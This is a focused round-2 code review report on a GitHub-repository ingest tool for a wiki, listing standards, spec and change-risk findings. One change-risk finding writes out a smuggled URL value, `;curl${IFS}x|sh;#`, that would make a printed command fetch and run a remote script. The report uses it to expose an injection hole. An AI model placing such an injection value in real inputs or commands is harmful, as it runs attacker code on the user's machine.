# Review report, round 2 (focused) — 244-repo-ingest-code-check

Fixed point 3eefe7e (merge-base 3eefe7e, resolves); round-2 scope = `git diff ec718ac HEAD -- . ':!.do-code-change'` (HEAD 5f549a6, tree clean; 1,563 diff lines, about 650 changed lines over 25 files, one part per axis). All three lenses ran as unnamed foreground `code-reviewer-lens` spawns; the harness returned each as a background launch and each report came back by completion notification. `removed-line-history.py --base ec718ac` ran once on the HIGH and MEDIUM files (exit 0, 55 removed lines, 52 searched); its FIX marks come from the words "fix round" in this change's own commit messages (and three older commits), not from security fixes.

Files the earlier round reviewed and this fix round did not touch are out of this round; nothing is raised in them.

## Standards

- [suggestion] S2 `scripts/wiki-promote.py:505`, `scripts/wiki-update.py:924`, `scripts/_repo_raw.py:108` — the repo-raw test `is_github_repo_raw(raw)` runs three times on the same path; the two callers pre-filter only to stay silent.
  Fix: one helper in `_repo_raw.py` (e.g. `repo_raw_to_trim(raw) -> Path | None`) that the callers use.
- [suggestion] S2 `scripts/_repo_raw.py:29-39` — `is_github_repo_raw` parses the frontmatter twice (`split_frontmatter` then `FRONTMATTER_BLOCK.match` and `text[m.end():]`); `split_frontmatter` already returns the body.
  Fix: `fm, body = split_frontmatter(text)` and `re.search(r"^## Size summary$", body, re.M)`.
- [suggestion] S2 `tests/scripts/test_repo_raw.py` — five new tests carry the same `try: ... except ImportError as exc: check(f"{name}: scripts/_repo_raw.trim_repo_raw exists", False, exc)` block.
  Fix: import `trim_repo_raw` once at module top, or one helper.
- [suggestion] [eval-case-writer] S2 `tests/skills/wiki-update/check.py:1303` and `:1571` add the same "no command in the session runs, tests or installs the repo's files" check; `:1330` and `:1637` add the same "raw has a `## Size summary` heading" check.
  Fix: one call per check, placed once for the kinds that need it.
- [suggestion] [eval-case-writer] G25/S2 `tests/skills/wiki-update/check.py:1666` — an inline pattern `\b(?:stubs?|hard-?coded|constants?|ignores?|always (?:returns?|passes)|notimplementederror|placeholders?)\b` repeats `_MISMATCH`.
  Fix: a module-level named pattern shared with `_MISMATCH`.
- [suggestion] [eval-case-writer] G19 `tests/skills/wiki-update/check.py:~1685` — the date-form logic (`_dt`, `_days`, `_forms`, `_fl`, `_dated`) sits inline in `check()`.
  Fix: `def _date_forms(path) -> set[str]`, called once.
- [suggestion] C2 `scripts/_repo_raw.py` (`trim_repo_raw` docstring, `:99-104`), `framework-docs/wiki-authoring-best-practices.md:65`, `_repo_raw.py:10-12` — the texts say the header "lists fewer files than it counts", while `split_sections` refuses on any difference (`if counted and int(counted.group(1)) != have:`, `_repo_raw.py:68`); the `trim_repo_raw` docstring omits the count case.
  Fix: "lists a different number of files than it counts" in all three, and add the count case to `trim_repo_raw`'s docstring.
- [suggestion] R15 `tests/scripts/test_fetch_repo_code.py` `docs_only_repo_with_a_control_character_path_lists_it_under_the_no_code_line` — the label says the bad path is "listed after" the no-code line; the assertion only checks both are in the summary.
  Fix: assert `summary.index("No code files") < summary.index("- `b\\x0ac.md`")`.
- [nit] C1 `scripts/_repo_raw.py:6` "(Mark's rule)" and `scripts/wiki-update.py` "(task #244, Mark: one way in, however the link arrives)" — a person's name as provenance in a comment.
  Fix: keep "task #244", drop the name.
- [nit] S2 `scripts/wiki-update.py` `repo_fetcher_hint` — `github_repo_url(url)` is called twice (`owner_repo = ... or ...`, `shown = url if github_repo_url(url) else ...`).
  Fix: `strict = github_repo_url(url)` once.
- [nit] G16/G19 `scripts/wiki-update.py:977` (`repo_link = next((u for u, is_repo in (...) if is_repo(u)), None)`) and `scripts/wiki-fetch-repo.py:298` (`skipped = [... if prose_files([path]) or select_code([(path, size, oid)])]`) — dense one-liners.
  Fix: name each predicate in a plain `if`.
- [nit] S2 `scripts/wiki-fetch-repo.py:~236` — `subprocess.run(["git", "ls-tree", ...], cwd=dest, capture_output=True)` repeats `git()` without its text options.
  Fix: give `git()` a bytes keyword and call it.
- [nit] R3 `scripts/_source_identity.py` — `github_repo_link` (lenient) beside `github_repo_url` (strict) are two words for near-one concept.
  Fix: name the lenient one for what it accepts (e.g. `github_repo_any_form`).
- [nit] N7 `tests/scripts/test_global_toolset.py` `_load_tier_rubric` — `sys.path.insert(0, ...)` on every call, which the name does not say.
  Fix: insert once at module top, or guard with `if str(...) not in sys.path`.

Unverified:
- `tests/scripts/test_wiki_update_fixture_repos.py` `clone_without_the_env_mapping_exits_3_with_no_raw` reaches github.com from the unit suite (its docstring now says so); not confirmed whether this suite marks network tests.
- `trim_leaves_a_raw_a_staged_entry_cites_untouched` relies on `citing_entries` scanning `_inbox/proposed/`; `scripts/_raw_dedup.py` was not read by the lens (the Spec lens read `_raw_dedup.py:74`).

Coverage (language: only Python has a section; `.md` and `.json` files were reviewed on the language-agnostic rules alone; the prescan items were not raised):

| Rule | Verdict | Search |
|---|---|---|
| S1 Mysterious Name | clear | every added identifier read in context |
| S2 Duplicated Code | found | findings 1-5, 10 |
| S3 Feature Envy | clear | new functions read |
| S4 Data Clumps | clear | added tuples read |
| S5 Primitive Obsession | clear | `keep: list[str]` read |
| S6 Repeated Switches | clear | `kind ==` branches read |
| S7 Shotgun Surgery | clear | `repo-no-readme` edits read across cases.json and check.py |
| S8 Divergent Change | clear | each touched module's added code read |
| S9 Speculative Generality | clear | no interface added |
| S10 Message Chains | clear | only `split_frontmatter(text)[0]` |
| S11 Middle Man | clear | read |
| S12 Refused Bequest | clear | no subclass |
| G25 Magic numbers | clear | `LEFT_OUT_LISTED`, `DEFAULT_MAX_CODE_KB` named |
| F3 Flag Argument | clear | no new boolean parameter |
| R1 Answers and mutates | clear | new functions read |
| N7 Hidden Side Effect | found | last finding |
| C5 Commented-out code | clear | diff read |
| R26 New code nothing uses | clear | each new function has a caller in the diff; `tier_rubric_text`/`SPEC_NAME` have no importer left in scripts/ (Grep) |
| Comments and docstrings (C1, C2, C3, R2) | found | C1 and C2 findings |
| Names (N2, N3, N5, N6, R3) | found | R3 finding |
| Functions and control flow | found | G16/G19 findings |
| Classes, modules and boundaries | clear | diff read |
| Error handling (R7-R11, G4) | clear | `AmbiguousRaw` messages carry counts and paths; `_rmtree`'s swallowed OSError is documented |
| Boundary conditions (G3, G33, G26, G2) | clear | empty candidates, no frontmatter match read |
| Tests (T1-T6, R12-R15) | found | R15 finding; R14 clear with one unverified item |
| Refactoring and scope (R21-R25) | clear | diff read |
| Python Types PY1-PY3 | clear | none added |
| Python Exceptions and async PY4-PY6 | n/a | no async code |
| Python Dependencies PY7-PY8 | clear | stdlib; `shutil.rmtree(onexc=)` needs 3.12 and pyproject says `>=3.12` |
| Python tests PY9-PY11 | clear | no mocks; plain-function `TESTS` tuple is the repo's convention |

Read depth: every changed line of the 25 files read in full (see the file table).

Well built: the control-character paths are tested with git-built repos holding real line breaks and tabs, with one assertion per escaped form, and each repo-raw mark has its own refusal test.

## Spec

- [suggestion] `scripts/_source_identity.py:74` — `github_repo_link` misses some link forms, so a `--source-url` in those forms still reaches the README-only route.
  - Intent (review-triage-round-1.md, item 3): "the one rule also catches `--source-url` forms `github.com./o/r` (trailing dot), `github.com/o/r` (no scheme), `git@github.com:o/r(.git)`" (and its docstring: "any form a `--source-url` is written in").
  - Code: `GITHUB_SSH_LINK = re.compile(r"^(?:ssh://)?git@github\.com[:/]", re.I)`; not matched: `ssh://github.com/o/r`, `git+ssh://git@github.com/o/r.git`, `git+https://github.com/o/r`, `git@github.com.:o/r` (the Change risk lens adds `//github.com/o/r`, `github.com:443/o/r`, `https:/github.com/o/r`, `git://...`).
  - Affected: `scripts/wiki-update.py:977-981` lets such a link through to a README-only filing.
  - Fix: widen the prefix pattern and strip a leading `//`, scheme and port before the host test; test each form on `--source-url`.
- [nit] `framework-docs/wiki-authoring-best-practices.md:65` — the trim's exception list drifts from the code.
  - Intent: "or when its sections cannot be told apart (a listed file's heading line occurs twice, or the header lists fewer files than it counts)".
  - Code: `scripts/_repo_raw.py:68` `if counted and int(counted.group(1)) != have:` refuses on any difference.
  - Fix: "or the header's file count differs from the list it reads" (same point as the Standards C2 finding).
- [nit] Instruction texts still test the type line alone: `agents/wiki-ingester/AGENT.md:81`, `skills/wiki-update/SKILL.md:25`, `skills/wiki-cycle/SKILL.md:108`, `skills/wiki-update/fetchers.md:60` ("... no `type: github-repo` ...").
  - Intent (`scripts/_repo_raw.py:30-31`): "A hand-made raw with the type line alone is no repo raw."
  - Affected: a type-only raw is filed by these instructions, then refused by the script (exit 2).
  - Fix: "lacks the fetcher's marks (`type: github-repo`, `commit:`, `## Size summary`)". Sibling sites of triage item 4.
- [nit] `.do-code-change/244-repo-ingest-code-check/plan.md:38,40` — stale intent: no control-character rule, and left-out reasons given as "`over cap | binary`" while the code adds `UNSAFE_PATH = "control character in the path"` (`scripts/wiki-fetch-repo.py:71`).
  Fix: amend plan lines 38 and 40.
- [nit] Stale comments and docstrings for the new guards: `scripts/_repo_raw.py:49` (`AmbiguousRaw` says only "occurs more than once"), `_repo_raw.py:101-103` (trim docstring: no count mismatch, no marks), `scripts/wiki-update.py:970-971` ("filed only from a raw wiki-fetch-repo.py made (`type:`"); sibling `tests/scripts/test_repo_raw.py:78` `sections()` still filters the decoy line.
  Fix: update the three texts; make the helper unfiltered or label it.
- [nit] [eval-case-writer] `tests/skills/wiki-cycle/check.py` `_check_repo_unsure` hard-codes `["compactor.py", "windows.py", "pyproject.toml"]`; the fixture folder also holds `scratchpad_compactor/__init__.py` (Glob), and the wiki-update check scans the folder (`_repo_code_names`).
  Fix: build the list from the fixture folder.

Unverified:
- `wiki-fetch-repo.py:70` `CONTROL_CHARS` excludes C1 (U+0080-U+009F) and U+2028/2029; no reader that breaks was traced.
- The fixture names return 404 (`checkpoints.md:93`, `:103`): the orchestrator's one-off run, recorded only; no automated check.
- `framework-version` on the changed framework docs (plan Decision D): no version change in the round-2 diff; the earlier state was not in the brief.
- `_trim_promoted_raw`'s topic root depends on `main()`'s `vault` (round-1 item, not in this diff).

Checks made:
- the pre-flight: `git rev-parse 3eefe7e` and `git merge-base 3eefe7e HEAD` resolve (3eefe7e); the round-2 diff is non-empty.
- `scripts/_repo_raw.py:68` compared with the docs' "fewer": the code refuses on `!=` (confirms the drift findings).
- `wiki-update.py:1101-1112`: `section_paths` is called inside `except ValueError`, so the new count `AmbiguousRaw` there leaves `held = []` and prints "--keep-raw-file X is no `## File:` or `## Code:` section" for a cut raw; the message names the wrong cause (no lens raised it; noted here, not a finding in a decided area).

| Spec item | Verdict | Search |
|---|---|---|
| 1 `_trim_promoted_raw` warns for a missing repo raw | clear | `wiki-promote.py:501-506`; the two wiring tests |
| 2 refusal text for a good raw | clear | `wiki-update.py:947-950`; `refused_route_for_a_good_repo_raw...` |
| 3 link forms, pins, fetcher command | found | missed forms (finding 1); trailing dot: fetcher rebuilds the clone URL from owner/name; pins hold |
| 4 one `is_github_repo_raw` | found | callers `wiki-update.py:979`, `wiki-promote.py:505`, `_repo_raw.py:108`; Grep `github-repo`: type-only instruction texts (finding 3) |
| 5a control-character paths | clear | `wiki-fetch-repo.py:247-251,293-297`; the two new tests |
| 5b header-count check | clear | `_repo_raw.py:63-70` matches the deliberate deviation |
| 6 `--unsure-yes` in the never list | clear | `AGENT.md:37-40`, seed page `:108-109`; `skills/wiki-cycle/SKILL.md:124` |
| 7 framework doc section 3 and sibling statements | found | the "fewer" wording (finding 2); no raw-immutability claim left elsewhere (Grep) |
| 8 comments, constants, NUL branch, arithmetic | clear | `wiki-update.py:53-60`; docstring Exit line; named constants; 51 chars / 99 bytes |
| 9 `SPEC_NAME` / `tier_rubric_text` | clear | Grep: no `wiki-update.py` use; both tests load `_tier_rubric.py` |
| 10 test_repo_raw new tests | clear | `citing_entries` scans `_inbox/proposed` (`_raw_dedup.py:74`) |
| 11 unsure R, checker-fix | clear | `wiki-promote.py:387-398,787-792,818-829` |
| 12 wiring, json fence, code_kb, summary_of | clear | `had_heading` checks; exact compare |
| 13 network docstring | clear | `test_wiki_update_fixture_repos.py:7-13` |
| 14 replay 3-7 items | found | `REPO_FIXTURES` gone; `_rmtree`; `_NEG` without "only"; date check; `_DOUBT` identical; `_ran_repo_code` in both; fixture has no README and holds the three `code_markers`; one eval-case-writer nit |
| 15 Decisions/Invariants touched | clear | keep rule `_repo_raw.py:142-152`; Decision C code never quoted; selection and cap; one way in before any dedup or write; read-never-run (git-only subprocess calls); D8/D9; wiki-seed rule; sentence-final `.` keep rule |
| 16 amended plan vs code | found | signature, count check and `is_github_repo_raw` match `plan.md:46`; control-character rule absent from the plan (finding 4) |

Well built: the `--source-url` gate sits before any dedup, reuse or write; the trim fails closed on ambiguity, a second citer and a missing marker; the unsure state stays apart from the problem string, so a real problem still wins.

## Change risk

File table (risk from the diff alone; reads by axis; every changed line was read by each lens that reviews the file, the lenses name some files "in part" for the context they read around the diff hunks):

| File | Risk | Part | Standards | Spec | Change risk |
|---|---|---|---|---|---|
| scripts/wiki-fetch-repo.py | HIGH (external call: git clone of an untrusted repo, untrusted path names) | 1 | in full | in full (diff) | in full |
| scripts/_repo_raw.py | HIGH (irreversible in-place rewrite of a stored raw) | 1 | in full | in full | in full |
| scripts/wiki-update.py | MEDIUM (the gate on repo routes) | 1 | in full | in full (diff) | in full (changed lines + context) |
| scripts/wiki-promote.py | MEDIUM (state change) | 1 | in full | in full (diff) | in full (changed lines + context) |
| scripts/_source_identity.py | MEDIUM (URL identity for gate and fetcher) | 1 | in full | in full (diff) | in full |
| scripts/_tier_rubric.py | LOW (comments) | 1 | in full | in full | in full (diff) |
| agents/wiki-ingester/AGENT.md, wiki-seed/wiki-ingester.md | LOW (docs) | 1 | in full | in full | in full (diff) |
| framework-docs/wiki-authoring-best-practices.md | LOW (docs) | 1 | in full | in full | in full (diff) |
| tests/scripts/*.py (9 files) | LOW (tests) | 1 | in full | in full (diff) | in full (diff) |
| tests/skills/** (4 files + 2 fixture files; eval-case-writer's) | LOW (tests, fixtures) | 1 | in full | in full | in full (diff) |

Findings:

- [important] `scripts/wiki-update.py:938-941` — `repo_fetcher_hint` prints a command whose URL is untrusted text: `shown = url if github_repo_url(url) else f"https://github.com/{owner_repo[0]}/{owner_repo[1]}"` then `command = f"  wiki-fetch-repo.py --topic {topic} --url {shown} --ingested-by <who>"`. The query part of a URL is unchecked (`GITHUB_REPO_PATH` matches the path only) and owner/repo accept `[^/\s]+`, so `;`, `|`, `$` pass.
  Scenario: `--source-url 'https://github.com/o/r?a=;curl${IFS}x|sh;#'` is refused and the printed line runs `curl` if the session copies it; the `#` comments out `--ingested-by`. The raw-URL branch is pre-existing (the removed line printed `{url}`); the owner/repo branch is new. Exploitability: medium (needs a session to run the printed line).
  Fix: print `https://github.com/{owner}/{repo}` only when both parts match `[A-Za-z0-9._-]+`, else refuse with no command.
- [important] `scripts/_source_identity.py:63`, `scripts/wiki-update.py:1014` — a trailing-dot repo link now passes the gate and is stored as given. `source_key` (lines 115-116) keeps the dot, and `find_existing_by_url` compares by `source_key` (lines 613-618): a canonical `--source-url https://github.com/o/r` after an entry stored `https://github.com./o/r` is not deduplicated.
  Fix: the fetcher and `add_to_wiki` write the canonical link, and `source_key` drops a trailing dot on the host.
- [important] `scripts/_source_identity.py:73` — `GITHUB_BARE_HOST_LINK = re.compile(r"^(?:www\.)?github\.com\.?/", re.I)` does not match `//github.com/o/r`, `github.com:443/o/r`, `https:/github.com/o/r` or `git://...`, so the gate passes them (same root as the Spec lens's missed-forms finding; pre-existing for the old `github_repo_url`, which also returned None).
  Fix: strip a leading `//`, an optional scheme and a port before the host test; add tests.
- [suggestion] `scripts/wiki-fetch-repo.py:258,239` — prose files are read by path (`git show HEAD:{f.as_posix()}`) from a list decoded with `errors="replace"`. A non-UTF-8 `.md` name becomes a U+FFFD path that `git show` cannot find, so the whole fetch exits 3; two names that decode alike read one object, and the second `## File:` heading makes `split_sections` raise `AmbiguousRaw` (fails closed). Pre-existing; the code path reads by oid (`read_code`, line 150).
  Fix: read prose by oid too, and treat U+FFFD or non-UTF-8 names as unsafe like the control-character filter.
- [suggestion] `scripts/wiki-update.py:979`, `scripts/_repo_raw.py:38` — the gate checks that the raw is a repo raw but not that its `repo:` matches `repo_link`, so a raw for repo B can be cited by an entry for repo A. Pre-existing (the old check tested `type` only).
  Fix: compare `repo:` with the link's owner/repo.
- [suggestion] `scripts/wiki-fetch-repo.py:283` — `source_url: {url.strip()}` keeps interior control characters, so a literal newline in `--url` (inside the query, which `github_repo_url` ignores) adds a frontmatter line. Needs a literal newline in argv; exploitability low.
  Fix: refuse a `--url` containing `CONTROL_CHARS`, exit 2.
- [nit] `scripts/_source_identity.py:63` — `rstrip(".")` accepts `github.com..` while the bare-form regex allows one dot. Stricter only; the fetch uses the canonical host.

Regressions: none found — searched `ls-tree`, `b"\0"`, `github-repo`, `README alone`, `github_repo_url`. The removed `type == github-repo` checks are replaced by a stricter predicate; commit 34e933d's `--no-checkout` and cat-file read are kept; `github_repo_link` is a superset of `github_repo_url` for http(s) input and `--source` still uses `github_repo_url`, so no route opens.

Untested changes:

| Function | Risk | What no test covers |
|---|---|---|
| `repo_fetcher_hint` owner/repo branch | HIGH-ish | printed command never checked for shell metacharacters |
| `github_repo_link` `//`, port, other scheme forms | MEDIUM | only `github.com.`, `github.com/`, `git@` are tested |
| `wiki-fetch-repo` prose read by path | HIGH | non-UTF-8 and U+FFFD names |
| trailing-dot dedup via `source_key` | MEDIUM | tests pin `shown` only, not the dedup key |
| `url.strip()` header line | MEDIUM | an interior control character in `--url` |
| gate provenance (`repo:` vs link) | MEDIUM | a raw for another repo is not tested |

Attacker path, `wiki-fetch-repo.py`: the owner of a GitHub repository the wiki ingests; the entry point is a file name in the repo. Control characters are now left out and listed escaped, so no name ends a header list line; the remaining routes are the non-UTF-8 name (fetch exits 3, or the second heading raises `AmbiguousRaw` and the raw is never trimmed), which is denial of the ingest, not code execution. Exploitability: easy to make, effect low. `_repo_raw.py`: a hand-edited raw would have to carry `type: github-repo`, a `commit:` and a `## Size summary` line; a README line `## Size summary` in a raw lacking the fetcher's header passes the third mark (not shown to reach a harmful trim: the trim keeps only README, quoted docs and marked files and fails closed on a second citer).

Unverified:
- `urllib.parse.urlsplit` drops `\t\r\n`, which would matter for the newline vector; settle with `python -c "import urllib.parse as u; print(u.urlsplit('https://github.com/o/r?x\ntype: t'))"`.
- U+2028, U+0085 and U+2029 in a path are not in `CONTROL_CHARS`; `str.splitlines` consumers (`scripts/wiki-raw-parts.py:138`) would split there; not traced.
- Raws the pre-#244 fetcher wrote may lack `commit:` or `## Size summary`; `is_github_repo_raw` would now refuse them; settle by reading one such raw.
- `find_existing_by_url` was not opened; the dedup path is taken from its docstring (lines 613-618).

Checks made:
- the removed-line history for the five scripts was read whole (exit 0); no removed line was a security fix of an earlier task.

Well built: the fetcher reads code by object id with no checkout and no symlink follow, and the trim fails closed on ambiguity and on a changed header count.
Limits: no shell, nothing was run; `wiki-update.py` and `wiki-promote.py` were read at the changed lines and listed callers only.

## Summary

Standards: 14 findings (worst: suggestion, duplicated repo-raw gate and doc/code drift on the count check; 5 are in eval-case-writer's files). Spec: 6 findings (worst: suggestion, `github_repo_link` misses some link forms; one is eval-case-writer's). Change risk: 7 findings (worst: important, the printed fetcher command is built from untrusted URL text; important too: trailing-dot dedup, missed link forms). The axes agree on three roots: the header-count wording in the docs (Standards and Spec), the link forms `github_repo_link` does not cover (Spec and Change risk), and the instruction texts that still test the type line alone (Spec). The findings in `tests/skills/**` go back through eval-case-writer. Acting on the findings is advised; no finding sits in auth, sessions, tokens or a data migration, so the needs-a-human bucket is empty.

VERDICT: Standards FINDINGS · Spec FINDINGS · Change risk FINDINGS · needs-a-human 0
